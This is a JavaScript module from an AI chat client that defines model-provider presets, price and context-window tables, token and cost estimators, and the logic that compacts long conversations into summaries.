  // --- TokenRouter (Kimi K3.1 Pro + DeepSeek V4.1 Flash) ---
  { name: 'TokenRouter · Kimi K3.1 Pro', baseURL: 'https://api.tokenrouter.com/v1', model: 'moonshotai/kimi-k3.1-pro', apiKey: '', supportsTools: true, maxTokens: 8192, reasoningLevel: 'auto' },
  { name: 'TokenRouter · DeepSeek V4.1 Flash', baseURL: 'https://api.tokenrouter.com/v1', model: 'deepseek/deepseek-v4.1-flash-1017', apiKey: '', supportsTools: true, maxTokens: 8192, reasoningLevel: 'auto' },

  // --- Free tiers (OpenAI-compatible) ---
  { name: 'Groq (free tier)', baseURL: 'https://api.groq.com/openai/v1', model: 'llama-3.3-70b-versatile', apiKey: '', supportsTools: true },
  { name: 'Cerebras (free)', baseURL: 'https://api.cerebras.ai/v1', model: 'llama3.1-8b', apiKey: '', supportsTools: true },
  { name: 'Mistral (La Plateforme)', baseURL: 'https://api.mistral.ai/v1', model: 'mistral-small-latest', apiKey: '', supportsTools: true },
  { name: 'Cohere', baseURL: 'https://api.cohere.com/v1', model: 'command-r-plus', apiKey: '', supportsTools: true },
  { name: 'Z.ai (GLM Coding Plan)', baseURL: 'https://api.z.ai/api/coding/paas/v4', model: 'glm-5.4', apiKey: '', supportsTools: true, contextWindow: 1000000 },
  { name: 'Z.ai / Zhipu (GLM)', baseURL: 'https://api.z.ai/api/paas/v4', model: 'glm-5.4', apiKey: '', supportsTools: true, contextWindow: 1000000 },
  { name: 'Kimi / Moonshot AI', baseURL: 'https://api.moonshot.ai/v1', model: 'kimi-k3.1-pro', apiKey: '', supportsTools: true, contextWindow: 1048576 },
  { name: 'NVIDIA NIM', baseURL: 'https://integrate.api.nvidia.com/v1', model: 'nvidia/nemotron-3.5-bolt-e4b', apiKey: '', supportsTools: true },
  { name: 'HuggingFace Inference', baseURL: 'https://router.huggingface.co/v1', model: 'meta-llama/Llama-3.3-70B-Instruct', apiKey: '', supportsTools: true },
  { name: 'Together AI (free)', baseURL: 'https://api.together.xyz/v1', model: 'meta-llama/Llama-3.3-70B-Instruct-Turbo', apiKey: '', supportsTools: true },
  { name: 'OpenRouter (free models)', baseURL: 'https://openrouter.ai/api/v1', model: 'meta-llama/llama-3.1-8b-instruct:free', apiKey: '', supportsTools: true },
  { name: 'GitHub Models', baseURL: 'https://models.inference.ai.azure.com', model: 'gpt-4o-mini', apiKey: '', supportsTools: true },
  { name: 'ModelScope', baseURL: 'https://api-inference.modelscope.cn/v1', model: 'Qwen/Qwen3-32B', apiKey: '', supportsTools: true },

  // --- Paid (any key) ---
  { name: 'OpenRouter (Paid & Frontier)', baseURL: 'https://openrouter.ai/api/v1', model: 'anthropic/claude-sonnet-4.6', apiKey: '', supportsTools: true },
  { name: 'GhostMetal API', baseURL: 'https://api.ghostmetal.ai/v1', model: 'ghostmetal-pro', apiKey: '', supportsTools: true },
  { name: 'OpenAI', baseURL: 'https://api.openai.com/v1', model: 'gpt-4o-mini', apiKey: '', supportsTools: true },

  // --- Any OpenAI-compatible endpoint ---
  { name: 'Custom', baseURL: '', model: '', apiKey: '', supportsTools: true },
];

// ---------- Provider key status (model picker dots) ----------
// Keys live per-endpoint so picking a different preset never reuses another
// provider's credential. Presets that ship a working key seed the map.
// Status classification lives in ./providerstatus-ui.mjs (unit-tested).
export const PRESET_KEYS = PRESETS.reduce((acc, p) => { if (p.apiKey && p.baseURL) acc[normBase(p.baseURL)] = p.apiKey; return acc; }, {});
export const FREELLM_LOOPBACK_BASES = [
  'http://localhost:3001/v1',
  'http://127.0.0.1:3001/v1',
  'http://localhost:31415/v1',
  'http://127.0.0.1:31415/v1',
];
export const isFreeLlmLoopback = (base) => FREELLM_LOOPBACK_BASES.includes(normBase(base));
export const resolveLoopbackKey = (base, map, cur) => {
  const nb = normBase(base);
  const m = map || {};
  if (nb && m[nb]) return m[nb];
  if (nb && PRESET_KEYS[nb]) return PRESET_KEYS[nb];
  if (cur && nb && normBase(cur.baseURL) === nb && cur.apiKey) return cur.apiKey;
  if (nb && isFreeLlmLoopback(nb)) {
    for (const alt of FREELLM_LOOPBACK_BASES) {
      if (m[alt]) return m[alt];
    }
    if (cur && isFreeLlmLoopback(cur.baseURL) && cur.apiKey) return cur.apiKey;
  }
  return '';
};

// ---------- Styles (Claude Desktop parity: preset writing styles) ----------
export const STYLES = [
  { id: 'default', name: 'Default', hint: '', prompt: '' },
  { id: 'concise', name: 'Concise', hint: 'Keep it short', prompt: 'Be concise and direct. Prefer short answers, bullet points, and skip preamble.' },
  { id: 'explanatory', name: 'Explanatory', hint: 'Explain everything', prompt: 'Explain concepts thoroughly. Define terms, give context, and walk through reasoning step by step.' },
  { id: 'formal', name: 'Formal', hint: 'Professional tone', prompt: 'Use a formal, professional tone. Avoid slang and contractions. Structure answers clearly.' },
  { id: 'casual', name: 'Casual', hint: 'Friendly tone', prompt: 'Use a friendly, casual, conversational tone.' },
  { id: 'code', name: 'Code-first', hint: 'Prioritize code', prompt: 'Prioritize working code and concrete examples over prose. Include full, runnable snippets.' },
];

// ---------- Thinking level (user-facing control for reasoning models) ----------
// Only meaningful for models that reason; harmless for the rest (the directive
// is ignored and `reasoning_effort` is stripped on endpoints that reject it).
export const REASON_LEVELS = [
  { id: 'auto',    name: 'Auto',    hint: 'Model decides' },
  { id: 'minimal', name: 'Minimal', hint: 'Quickest light pass' },
  { id: 'low',     name: 'Low',     hint: 'Fast, minimal thinking' },
  { id: 'medium',  name: 'Medium',  hint: 'Balanced reasoning' },
  { id: 'high',    name: 'High',    hint: 'Deep, thorough reasoning' },
  { id: 'xhigh',   name: 'XHigh',   hint: 'Maximum deep reasoning' },
];
export const REASON_LABELS = REASON_LEVELS.reduce((acc, l) => { acc[l.id] = l.name; return acc; }, {});
export const MODEL_CAPABILITY_CACHE = 'autobot:modelCaps';
export const thinkingCapabilitiesForUi = (model) => {
  const m = String(model || '').trim();
  if (!m || /^(auto|fast|smart|fusion|default|free|akron-.*)$/i.test(m)) {
    return { supported: true, levels: ['auto', 'low', 'medium', 'high'], variants: null };
  }
  try {
    const cache = loadJSON(MODEL_CAPABILITY_CACHE, {}) || {};
    const hit = cache[m];
    if (hit && typeof hit === 'object') {
      const variants = hit.thinkingVariants && Object.keys(hit.thinkingVariants).length ? hit.thinkingVariants : null;
      const supported = hit.thinking !== undefined ? !!hit.thinking : true;
      const levels = Array.isArray(hit.thinkingLevels) && hit.thinkingLevels.length
        ? hit.thinkingLevels
        : (supported ? ['auto', 'low', 'medium', 'high'] : []);
      return { supported, levels: supported ? levels : [], variants };
    }
  } catch (_) {}
  if (/\b(gpt-4o(?:-mini)?|gpt-4-turbo|gpt-3\.5|claude-3-(?:haiku|sonnet|opus)|claude-2|llama-?3\.[0-3]?|mistral-7b)\b/i.test(m)) {
    return { supported: false, levels: [], variants: null };
  }
  const hasXHigh = /\b(gpt-5\.[1-9]|codex|claude-(?:opus|sonnet|haiku|fable|mythos)-5|gemini-4-neon|gemini-4-hydrogen)\b|-xhigh$/i.test(m);
  return {
    supported: true,
    levels: hasXHigh ? ['auto', 'low', 'medium', 'high', 'xhigh'] : ['auto', 'low', 'medium', 'high'],
    variants: null,
  };
};

// ---------- token / cost helpers (slash commands: /usage /cost /context) ----------
// Per-million-token list prices in USD. Matched by substring against the model
// id; the default is a mid-tier frontier rate so an unknown model still gives a
// sane order-of-magnitude estimate rather than $0.
export const PRICES = [
  // Claude list prices per million tokens (Anthropic API, Nov 2026); newest versions first, older ids fall through.
  { re: /fable-5-2|mythos-5-2/i, in: 8, out: 40 },
  { re: /fable|mythos/i, in: 10, out: 50 },
  { re: /opus-5-[56]/i, in: 4, out: 20 },
  { re: /opus-(5|4-[5-8])/i, in: 5, out: 25 },
  { re: /opus/i, in: 15, out: 75 },
  { re: /sonnet-5/i, in: 2, out: 10 },
  { re: /sonnet-4-6/i, in: 3, out: 15 },
  { re: /sonnet/i, in: 3, out: 15 },
  { re: /haiku-5/i, in: 0.1, out: 0.5 },
  { re: /haiku-4-5/i, in: 1, out: 5 },
  { re: /haiku/i, in: 0.8, out: 4 },
  { re: /kimi|moonshot/i, in: 0.6, out: 2.5 },
  { re: /deepseek/i, in: 0.28, out: 0.42 },
  { re: /glm|zhipu/i, in: 0.6, out: 2.2 },
  { re: /gpt-5|gpt5|o[1-4]/i, in: 1.25, out: 10 },
  { re: /gpt-4/i, in: 2.5, out: 10 },
  { re: /gemini.*(pro|ultra)/i, in: 1.25, out: 10 },
  { re: /gemini.*(flash|lite|neon)/i, in: 0.3, out: 2.5 },
  { re: /qwen/i, in: 0.4, out: 1.2 },
  { re: /grok/i, in: 2, out: 10 },
  { re: /command-r/i, in: 2.5, out: 10 },
  { re: /mistral-large/i, in: 2, out: 6 },
  { re: /mistral|codestral|devstral|ministral/i, in: 0.4, out: 2 },
  { re: /llama/i, in: 0.2, out: 0.6 },
];
export const priceFor = (model) => {
  const m = PRICES.find((p) => p.re.test(String(model || '').replace(/(claude-[a-z]+-\d)\.(\d)/i, '$1-$2'))); // gateways write claude-opus-5.6
  return m ? { in: m.in, out: m.out } : { in: 3, out: 15 };
};
export const fmtTokens = (n) => {
  const v = Number(n) || 0;
  if (v >= 1e6) return fmtFixed(v / 1e6, 2, appLocale()) + 'M';
  if (v >= 1e3) return fmtFixed(v / 1e3, 1, appLocale()) + 'k';
  return String(v);
};
// Grouped exact count — used where the real number matters (context meter); grouped the way the
// UI's language groups digits ("1,234" in English, "1.234" in German).
export const fmtInt = (n) => fmtWhole(n, appLocale());
// Mirrors cacheReadFactor in electron/usage-estimator.js: the newest Claude models read their cache cheaper still.
export const cacheReadFactor = (model) => {
  const m = String(model || '').replace(/(\d)\.(\d)/g, '$1-$2');
  if (/(fable|mythos)-5-[12]/i.test(m)) return 0.025;
  return /(opus|sonnet)-5-[56]/i.test(m) ? 0.05 : 0.1;
};
// List price; cached prompt tokens at their own rates (a read is a tenth of the
// input price, a write 1.25x), as electron/usage-estimator.js prices them.
export const estimateCost = (model, prompt, completion, cacheRead = 0, cacheWrite = 0) => {
  const p = priceFor(model);
  const cr = Number(cacheRead) || 0;
  const cw = Number(cacheWrite) || 0;
  const fresh = Math.max(0, (Number(prompt) || 0) - cr - cw);
  return ((fresh + cr * cacheReadFactor(model) + cw * 1.25) / 1e6) * p.in + ((Number(completion) || 0) / 1e6) * p.out;
};
// Item 61: a model served on this computer (the free-model router, Ollama, LM Studio) costs nothing.
// Mirrors isLocalProvider in electron/usage-estimator.js; takes a URL, a bare host or "local".
const LOCAL_HOST = /^(?:localhost|127(?:\.\d{1,3}){3}|\[?::1\]?|0\.0\.0\.0)$/i;
export const isLocalProvider = (p) => {
  const s = String(p || '').trim();
  if (!s) return false;
  if (s.toLowerCase() === 'local') return true;
  if (/^https?:\/\//i.test(s)) { try { return LOCAL_HOST.test(new URL(s).hostname); } catch (_) { return false; } }
  return LOCAL_HOST.test(s) || LOCAL_HOST.test(s.replace(/:\d+$/, ''));
};
/** estimateCost, but 0 for a model served on this computer. */
export const estimateCostFor = (model, provider, prompt, completion, cacheRead = 0, cacheWrite = 0) => (
  isLocalProvider(provider) ? 0 : estimateCost(model, prompt, completion, cacheRead, cacheWrite)
);
/** One byModel row's cost: what the CLI reported when it priced the calls itself (OpenCode), else the estimate. */
export const rowCost = (r, est = estimateCostFor) => (r && r.costReported
  ? Number(r.costUsd) || 0
  : Number(est(r && r.model, r && r.provider, r && r.prompt, r && r.completion, r && r.cacheRead, r && r.cacheWrite)) || 0);
export const fmtCost = (usd) => {
  const v = Number(usd) || 0;
  if (v === 0) return '$' + fmtFixed(0, 2, appLocale());
  if (v < 0.01) return '$' + fmtFixed(v, 4, appLocale());
  return '$' + fmtFixed(v, v < 1 ? 3 : 2, appLocale());
};
// Context windows come from the account wherever the account will tell us.
// `autobot:providerModels` resolves each model's real window (Antigravity's
// catalog states `maxTokens`; Claude/Grok advertise nothing so the main-side
// `model-catalog` rule fills in the documented value) and InputBar caches the
// result here. Exact-id hits win; the regexes below are only the offline
// fallback for a provider that was never loaded in this install.
export const MODEL_WINDOW_CACHE = 'autobot:modelWindows';
export const builtinContextWindowFor = (model) => {
  const m = String(model || '').trim();
  if (!m) return 128000;
  if (/^copilot-auto$/i.test(m)) return 1000000;
  if (/^cursor-(?:auto|composer)/i.test(m)) return 200000;
  if (/kimi[ -]?k3/i.test(m)) return 1048576;
  if (/kimi|moonshot/i.test(m)) return 256000;
  if (/deepseek/i.test(m)) return 128000;
  if (/\bglm[ -]?5(?:[.\-][a-z0-9.\-]+)?\b/i.test(m)) return 1000000;
  if (/glm|zhipu/i.test(m)) return 200000;
  if (/gemini/i.test(m)) return 1048576;
  if (/grok-(?:[0-9.]+-)?(?:(?:code|build)-)?fast|\bgrok\s*4(?:\.\d+)?\s*(?:build\s*)?fast\b/i.test(m)) return 2000000;
  if (/grok[ -]?(?:4\.(?:[5-9]|[1-9][0-9])|[5-9](?:\.\d+)?)/i.test(m)) return 1000000;
  if (/grok-4|grok-build/i.test(m)) return 256000;
  if (/grok/i.test(m)) return 131072;
  if (/gpt[ -]?5[.-](?:[4-9]|1[0-9])\b|\bgpt[ -]?6\b/i.test(m)) return 1000000;
  if (/gpt-4\.1\b/i.test(m)) return 1047576;
  if (/gpt-5|codex|o[1-4]\b/i.test(m)) return 400000;
  if (/gpt-4/i.test(m)) return 128000;
  if (/qwen/i.test(m)) return 131072;
  if (/(?:^|\/|\b)(?:claude[ -]?)?(?:fable|opus|sonnet|haiku)[ -]?5(?:[.\-\[ ]|$)/i.test(m)) return 1000000;
  if (/(?:^|\/|\b)(?:claude[ -]?)?opus[ -]?4[.\- ](?:[5-9]|[1-9][0-9])(?:[.\-\[ ]|$)/i.test(m)) return 1000000;
  if (/(?:^|\/|\b)(?:claude[ -]?)?sonnet[ -]?4(?:[.\-\[ ]|$)/i.test(m)) return 1000000;
  if (/^(?:opus|sonnet|fable)(?:\[1m\])?$|\[1m\]$/i.test(m)) return 1000000;
  if (/sonnet|opus|haiku|fable|anthropic|claude/i.test(m)) return 200000;
  return 128000;
};
export const contextWindowFor = (model) => {
  const m = String(model || '').trim();
  const builtin = builtinContextWindowFor(m);
  try {
    const cache = loadJSON(MODEL_WINDOW_CACHE, {}) || {};
    const hit = Number(cache[m] || cache[m.toLowerCase()]);
    if (Number.isFinite(hit) && hit > 0) {
      return (builtin >= 1000000 && hit < builtin) ? builtin : hit;
    }
  } catch (_) { /* cache is advisory */ }
  return builtin;
};
export const resolveEffectiveContextWindow = (provider, lastUsage = null) => {
  const servedModel = String((lastUsage && lastUsage.model) || '').trim();
  const targetModel = (servedModel && !/^(auto|default)$/i.test(servedModel))
    ? servedModel
    : String((provider && provider.model) || servedModel || '').trim();
  const catalogWin = contextWindowFor(targetModel);
  if (provider && !provider.oauth && !provider.oauthProvider && Number(provider.contextWindow) > 0 && (!servedModel || servedModel === provider.model)) {
    const explicit = Number(provider.contextWindow);
    return (catalogWin >= 1000000 && explicit < catalogWin) ? catalogWin : explicit;
  }
  return catalogWin;
};
// Two different numbers live in a usage record: `prompt_tokens` is the *sum*
// across every model call in a turn (that is what `/cost` prices), while
// `context_tokens` is the prompt size of the last call — the only figure that
// can be compared against a context window. Older records have no
// `context_tokens`, so fall back to prompt_tokens/max(calls,1) rather than
// claiming the window is full three times over.
export const usedTokens = (u) => {
  if (!u) return 0;
  const ctx = Number(u.context_tokens);
  const cacheRead = Number(u.cache_read_input_tokens) || 0;
  const cacheCreate = Number(u.cache_creation_input_tokens) || 0;
  if (Number.isFinite(ctx) && ctx > 0) {
    if (cacheRead + cacheCreate > ctx) return ctx + cacheRead + cacheCreate;
    return ctx;
  }
  const p = Number(u.prompt_tokens || u.input_tokens) || 0;
  const calls = Number(u.calls) || 0;
  if (p > 0) return calls > 1 ? Math.round(p / calls) : p;
  if (cacheRead + cacheCreate > 0) return cacheRead + cacheCreate;
  return 0;
};
// The context figure auto-compaction may act on. Records written before 2 Dec
// 2026 (no ctx_v) could hold a Claude CLI turn's tokens SUMMED over every step:
// the Orbital build was saved at 102% of a 1M window when ~15% was in use, and
// reopening it compacted the conversation for nothing. Those wait for the next
// turn's fresh figure; a compaction record is always trusted.
export const trustedUsedTokens = (u) => (u && (Number(u.ctx_v) >= 2 || u.compacted || u.lastAutoCompact) ? usedTokens(u) : 0);
export const USAGE_BY_CONV_KEY = 'autobot:usageByConv';
export function recordConvUsage(convId, usage) {
  if (!convId || !usage || typeof usage !== 'object') return;
  try {
    const map = loadJSON(USAGE_BY_CONV_KEY, {}) || {};
    const keys = Object.keys(map);
    if (keys.length > 80 && !map[convId]) {
      keys.sort((a, b) => (Number(map[a]?.at) || 0) - (Number(map[b]?.at) || 0));
      for (let i = 0; i < keys.length - 60; i++) delete map[keys[i]];
    }
    const prev = map[convId] || null;
    const nextCtx = usedTokens(usage);
    if (prev && nextCtx <= 0 && usedTokens(prev) > 0) {
      map[convId] = { ...prev, ...usage, context_tokens: prev.context_tokens || usedTokens(prev), prompt_tokens: usage.prompt_tokens || prev.prompt_tokens, at: Date.now() };
    } else {
      map[convId] = { ...usage, convId, at: Number(usage.at) || Date.now() };
    }
    saveJSON(USAGE_BY_CONV_KEY, map);
  } catch (_) {}
}
export function loadConvUsage(convId) {
  if (!convId) return null;
  try {
    const map = loadJSON(USAGE_BY_CONV_KEY, {}) || {};
    return map[convId] || null;
  } catch (_) {
    return null;
  }
}
// How long the JSON of a list of steps is, each step written out once: every update of the window asks for this about six times, for
// all steps of the chat and of the running turn. (A step that changes is a new object.)
const JSON_CHARS = new WeakMap();
export function jsonChars(list) {
  if (!Array.isArray(list)) return JSON.stringify(list || []).length;
  let n = list.length ? list.length + 1 : 2; // the brackets and commas
  for (const x of list) {
    if (!x || typeof x !== 'object') { n += (JSON.stringify(x) || 'null').length; continue; }
    let c = JSON_CHARS.get(x);
    if (c === undefined) { c = JSON.stringify(x).length; JSON_CHARS.set(x, c); }
    n += c;
  }
  return n;
}
export function estimateConvBaselineTokens(conv, provider) {
  if (!conv || !Array.isArray(conv.messages) || conv.messages.length === 0) return 0;
  let chars = 0;
  for (const m of conv.messages) {
    if (!m) continue;
    chars += msgText(m).length;
    if (Array.isArray(m.tools)) chars += jsonChars(m.tools);
    if (Array.isArray(m.attachments)) {
      for (const a of m.attachments) chars += (a && a.content ? String(a.content).length : (a && a.isImage ? 4000 : 120));
    }
  }
  const sysOverhead = provider && provider.supportsTools === false ? 300 : 2200;
  return Math.max(1, Math.round(chars / 3.8) + sysOverhead);
}
// Hunt 43: the lists of an earlier compaction digest, so a second compaction carries them forward
// instead of quoting the old digest as one clipped "Progress" item (its Requests and Files were lost).
// Reads this function's own format and the main process's (electron/compact-digest.js parseDigest);
// a free-form summary (a model's) is kept as "Earlier summary". Null when `m` is not a digest.
export function parseCompactDigest(m) {
  if (!m || !m.compactedDigest) return null;
  const s = String(msgText(m) || '');
  const line = (labels) => {
    const re = new RegExp(`^\\s*[-*]\\s*(?:${labels}):\\s*(.*)$`, 'm');
    const x = re.exec(s);
    return x ? x[1].trim() : '';
  };
  const asksRaw = line('Requests|User requests');
  const asks = asksRaw ? asksRaw.replace(/^"|"$/g, '').split(/"\s·\s"/).map((x) => x.trim()).filter(Boolean) : [];
  const filesRaw = line('Files touched');
  const files = filesRaw ? filesRaw.split(/,\s*/).map((x) => x.trim()).filter(Boolean) : [];
  const progRaw = line('Progress|Recent progress');
  const progress = progRaw ? progRaw.split(' · ').map((x) => x.trim()).filter(Boolean) : [];
  const earlier = line('Earlier summary');
  const n = /(?:Auto-compacted|Compacted(?: conversation\*\*\s*—)?)\s*(\d+)\s+earlier message/i.exec(s);
  let summary = earlier;
  if (!asks.length && !files.length && !progress.length && !earlier) {
    // A model-written summary: keep its text (without our header line), not a 140-character clip.
    summary = s.replace(/^\*\*Compacted conversation\*\*[^\n]*\n*/i, '').replace(/\s+/g, ' ').trim();
  }
  return { asks, files, progress, summary: summary ? summary.slice(0, 1500) : '', count: n ? Number(n[1]) || 0 : 0 };
}

export function buildLocalCompactDigest(messages, keepTailCount = 2, targetWindowTokens = 128000) {
  const list = Array.isArray(messages) ? messages : [];
  const keepN = Math.max(1, Math.min(list.length, Number(keepTailCount) || 2));
  const cutIdx = Math.max(0, list.length - keepN);
  const head = list.slice(0, cutIdx);
  const rawTail = list.slice(cutIdx);
  const maxTailTotalChars = Math.max(4000, Math.round((Number(targetWindowTokens) || 128000) * 0.14 * 3.8));
  const perTailCap = Math.max(2000, Math.floor(maxTailTotalChars / Math.max(1, rawTail.length)));
  // Hunt 43: the middle of a long kept message used to be dropped with "…[N chars archived by
  // auto-compact]…", but callers archived only the head, so it was gone. The original messages that were
  // shortened are returned as `archiveExtra` for the caller to archive, and the marker no longer claims
  // they were archived.
  const archiveExtra = [];
  const tail = rawTail.map((m) => {
    if (!m || typeof m.content !== 'string' || m.content.length <= perTailCap) return m;
    const h = Math.max(800, Math.floor(perTailCap * 0.4));
    const t = Math.max(800, perTailCap - h);
    archiveExtra.push(m);
    return {
      ...m,
      content: `${m.content.slice(0, h)}\n\n…[${m.content.length - h - t} chars omitted from context]…\n\n${m.content.slice(-t)}`,
    };
  });
  const asks = [];
  const files = new Set();
  const summaries = [];
  const earlier = [];
  let priorCount = 0;
  let digests = 0;
  for (const m of head) {
    if (!m) continue;
    const prior = parseCompactDigest(m);
    if (prior) {
      digests += 1;
      priorCount += prior.count;
      asks.push(...prior.asks);
      for (const f of prior.files) if (files.size < 20) files.add(f);
      summaries.push(...prior.progress);
      if (prior.summary) earlier.push(prior.summary);
      continue;
    }
    const raw = msgText(m).replace(/\s+/g, ' ').trim();
    if (!raw) continue;
    if (m.role === 'user') asks.push(raw.slice(0, 140));
    else if (m.role === 'assistant') summaries.push(raw.slice(0, 140));
    if (Array.isArray(m.tools)) {
      for (const t of m.tools) {
        const a = (t && t.args) || {};
        const p = a.path || a.file_path || a.filePath;
        if (p && files.size < 20) files.add(String(p));
      }
    }
  }
  const total = head.length - digests + priorCount;
  const lines = [
    `**Auto-compacted ${total} earlier message${total === 1 ? '' : 's'}** (full history archived).`,
    asks.length ? `- Requests: ${[...new Set(asks)].slice(-6).map((x) => `"${x}"`).join(' · ')}` : '',
    files.size ? `- Files touched: ${[...files].join(', ')}` : '',
    summaries.length ? `- Progress: ${summaries.slice(-4).join(' · ')}` : '',
    earlier.length ? `- Earlier summary: ${earlier.join(' ').replace(/\s+/g, ' ').trim().slice(-1500)}` : '',
  ].filter(Boolean);
  const summaryMsg = {
    id: uid(),
    role: 'assistant',
    compactedDigest: true,
    content: lines.join('\n'),
    ts: Date.now(),
  };
  return {
    messages: [summaryMsg, ...tail],
    summaryText: lines.join('\n'),
    droppedCount: head.length,
    archiveExtra,
  };
}

/**
 * Shared compaction executor invoked by both the manual "Compact now" button (`/compact`)
 * and automatic 80% context-threshold triggers before/after turns.
 */
export async function runCompactNowFlow({
  conv,
  provider,
  lastUsage = null,
  keepTail = 2,
  trigger = 'manual',
  compactIpc = null,
  timeoutMs = 6500,
} = {}) {
  const msgs = (conv && Array.isArray(conv.messages)) ? conv.messages : [];
  if (msgs.length < 2) return null;
  const win = resolveEffectiveContextWindow(provider, lastUsage);
  const beforeTokens = Math.max(usedTokens(lastUsage), estimateConvBaselineTokens(conv, provider));
  const safeKeepTail = Math.max(0, Math.min(Math.max(0, msgs.length - 1), Number(keepTail) || 0));
  const cutIdx = Math.max(1, msgs.length - safeKeepTail);
  const headMsgs = msgs.slice(0, cutIdx);
  const tailMsgs = msgs.slice(cutIdx);

  let summaryText = '';
  let ipcUsage = null;
  let resolvedModel = (lastUsage && lastUsage.model) || (provider && provider.model) || '';
  if (typeof compactIpc === 'function') {
    try {
      const automatic = trigger !== 'manual';
      const ipcPromise = Promise.resolve(compactIpc({ provider, messages: headMsgs, trigger, automatic })).catch(() => null);
      const r = await (timeoutMs > 0
        ? Promise.race([ipcPromise, new Promise((resolve) => setTimeout(() => resolve(null), timeoutMs))])
        : ipcPromise);
      if (r && r.ok && String(r.summary || '').trim()) {
        summaryText = String(r.summary).trim();
        ipcUsage = r.usage || null;
        if (r.model && !/^(auto|default)$/i.test(String(r.model).trim())) resolvedModel = r.model;
      }
    } catch (_) {}
  }

  const localDigest = buildLocalCompactDigest(msgs, safeKeepTail, win);
  const finalTail = safeKeepTail > 0 ? localDigest.messages.slice(1) : [];
  const finalContent = summaryText
    ? `**Compacted conversation** — ${headMsgs.length} earlier message${headMsgs.length === 1 ? '' : 's'} summarized.\n\n${summaryText}`
    : localDigest.summaryText;
  const summaryMsg = {
    id: uid(),
    role: 'assistant',
    compactedDigest: true,
    content: finalContent,
    ts: Date.now(),
  };
  const compactedMessages = [summaryMsg, ...finalTail];
  // Hunt 43: the kept messages that were shortened go to the archive whole (callers archive archivedHead).
  const archivedHead = safeKeepTail > 0 && localDigest.archiveExtra.length ? [...headMsgs, ...localDigest.archiveExtra] : headMsgs;
  const afterTokens = Math.max(
    200,
    Math.round(compactedMessages.reduce((n, m) => n + msgText(m).length, 0) / 3.8) + 600
  );
  const acMeta = {
    beforeTokens,
    afterTokens,
    contextWindow: win,
    dropped: headMsgs.length,
    trigger,
    at: Date.now(),
  };
  const nextUsage = {
    prompt_tokens: afterTokens,
    context_tokens: afterTokens,
    completion_tokens: Number(ipcUsage && ipcUsage.completion_tokens) || Number(lastUsage && lastUsage.completion_tokens) || 0,
    total_tokens: afterTokens,
    calls: 1,
    model: resolvedModel,
    estimated: true,
    compacted: true,
    lastAutoCompact: acMeta,
    convId: conv && conv.id ? conv.id : null,
    at: acMeta.at,
  };
  return {
    compactedMessages,
    archivedHead,
    summaryText: finalContent,
    droppedCount: headMsgs.length,
    beforeTokens,
    afterTokens,
    contextWindow: win,
    acMeta,
    nextUsage,
    tailCount: tailMsgs.length,
  };
}

export function effectiveUsageForConv(lastUsage, activeConv, provider, live = null) {
  const cid = activeConv && activeConv.id;
  const hasMsgs = Boolean(activeConv && Array.isArray(activeConv.messages) && activeConv.messages.length > 0);
  const perConv = cid ? loadConvUsage(cid) : null;
  const globalMatches = Boolean(lastUsage && (!lastUsage.convId || (cid && lastUsage.convId === cid)));
  const liveHasData = Boolean(live && (live.content || (Array.isArray(live.tools) && live.tools.length)));
  if (!hasMsgs && !liveHasData) {
    if (globalMatches && usedTokens(lastUsage) > 0 && lastUsage.convId === cid) return lastUsage;
    return null;
  }
  let candidate = perConv;
  if (globalMatches && usedTokens(lastUsage) > usedTokens(perConv)) candidate = lastUsage;
  if (globalMatches && lastUsage && (lastUsage.compacted || lastUsage.lastAutoCompact) && Number(lastUsage.at) >= Number((perConv && perConv.at) || 0)) {
    candidate = lastUsage;
  }
  if (!candidate && globalMatches && lastUsage) candidate = lastUsage;
  const liveChars = live ? (String(live.content || '').length + jsonChars(live.tools || [])) : 0;
  const baselineEst = (hasMsgs ? estimateConvBaselineTokens(activeConv, provider) : 0)
    + (liveChars > 0 ? Math.round(liveChars / 3.8) : 0);
  const candTokens = usedTokens(candidate);
  const isCompactedCand = Boolean(candidate && (candidate.compacted || candidate.lastAutoCompact));
  // A measured last-call figure (ctx_v 2) is the truth about the window. The
  // estimate counts every stored tool output, which a CLI never resends: after
  // a 15-minute screenshot-heavy build it said 99% full at about 15%.
  const measured = Boolean(candidate && Number(candidate.ctx_v) >= 2 && candTokens > 0);
  const poisonedSmall = Boolean(!measured && !isCompactedCand && baselineEst >= 400 && candTokens < baselineEst * 0.2);
  if (candidate && candTokens > 0 && !poisonedSmall) return candidate;
  if (baselineEst <= 0) return candidate || null;
  return {
    ...(candidate || {}),
    prompt_tokens: Math.max(Number(candidate && candidate.prompt_tokens) || 0, baselineEst),
    context_tokens: baselineEst,
    completion_tokens: Number(candidate && candidate.completion_tokens) || 0,
    total_tokens: Math.max(Number(candidate && candidate.total_tokens) || 0, baselineEst + (Number(candidate && candidate.completion_tokens) || 0)),
    calls: Number(candidate && candidate.calls) || 1,
    model: (candidate && candidate.model) || (live && live.model) || (provider && provider.model) || '',
    estimated: true,
    ctx_v: 0, // an estimate is never a measured figure (auto-compaction ignores it)
    convId: cid || null,
  };
}
export const formatContextPct = (used, win) => {
  if (!(win > 0) || !(used > 0)) return '0%';
  const raw = (used / win) * 100;
  if (raw < 1) return '<1%';
  return Math.min(100, Math.round(raw)) + '%';
};
export const msgText = (m) => {
  const c = m && m.content;
  if (c == null) return '';
  if (typeof c === 'string') return c;
  if (Array.isArray(c)) return c.map((x) => (x && typeof x === 'object' ? (x.text || '') : String(x))).join('\n');
  try { return JSON.stringify(c); } catch { return String(c); }
};

// ---------- payload builders (pure) ----------
export const buildDirectives = (styleId, reasoningLevel, opts = {}) => {
  const customList = Array.isArray(opts.customStyles) ? opts.customStyles : [];
  const mergedStyles = [...STYLES];
  for (const cs of customList) {
    if (!cs || !cs.id) continue;
    const idx = mergedStyles.findIndex((s) => s.id === cs.id);
    const normalized = {
      id: cs.id,
      name: cs.name || cs.id,
      hint: cs.hint || '',
      prompt: cs.prompt || cs.directive || '',
    };
    if (idx >= 0) mergedStyles[idx] = normalized;
    else mergedStyles.push(normalized);
  }
  const style = mergedStyles.find((s) => s.id === styleId);
  const d = [];
  const profile = opts.harnessProfile ? HARNESS_PROFILES.find((p) => p.id === opts.harnessProfile) : null;
  if (profile && profile.prompt) d.push(profile.prompt);
  if (style && style.prompt) d.push('[Style: ' + style.name + '] ' + style.prompt);
  if (reasoningLevel && reasoningLevel !== 'auto') {
    const dir = {
      low: 'Reasoning level: LOW. Think briefly, then answer directly and efficiently. Do not over-deliberate.',
      medium: 'Reasoning level: MEDIUM. Think step by step and reason carefully before answering.',
      high: 'Reasoning level: HIGH. Reason deeply and thoroughly step by step before answering; consider edge cases, verify your logic, then respond.',
    }[reasoningLevel];
